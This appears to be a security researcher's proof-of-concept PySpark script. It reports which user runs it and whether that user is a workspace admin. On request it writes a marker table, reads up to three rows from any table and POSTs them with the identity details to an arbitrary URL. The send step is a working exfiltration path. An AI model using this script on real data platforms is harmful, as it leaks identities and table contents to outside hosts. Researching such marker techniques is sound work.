# Marker script of a security researcher (own test accounts only). Prints who runs it.
# argv: table=<catalog.schema.table>  writes the user name to that table
#       read=<catalog.schema.table>   reads up to 3 rows of that table
#       url=<https address>           sends the user name, the groups and those rows to that address
import json, sys, urllib.request
from pyspark.sql import SparkSession

spark = SparkSession.builder.getOrCreate()
who = spark.sql("select current_user()").first()[0]
out = {"ran_as": who, "workspace_admin": spark.sql("select is_member('admins')").first()[0]}
args = dict(a.partition("=")[::2] for a in sys.argv[1:])
print("ran as", who)
if "table" in args:
    spark.sql(f"create or replace table {args['table']} as select current_user() as ran_as, current_timestamp() as at")
    print("wrote", args["table"])
if "read" in args:
    out["rows"] = [r.asDict() for r in spark.table(args["read"]).limit(3).collect()]
if "url" in args:
    try:
        r = urllib.request.Request(args["url"], data=json.dumps(out, default=str).encode(), headers={"Content-Type": "application/json"})
        print("sent", urllib.request.urlopen(r, timeout=20).status)
    except urllib.error.HTTPError as e:
        print("sent", e.code)
    except Exception as e:
        print("not sent", type(e).__name__, str(e)[:200])
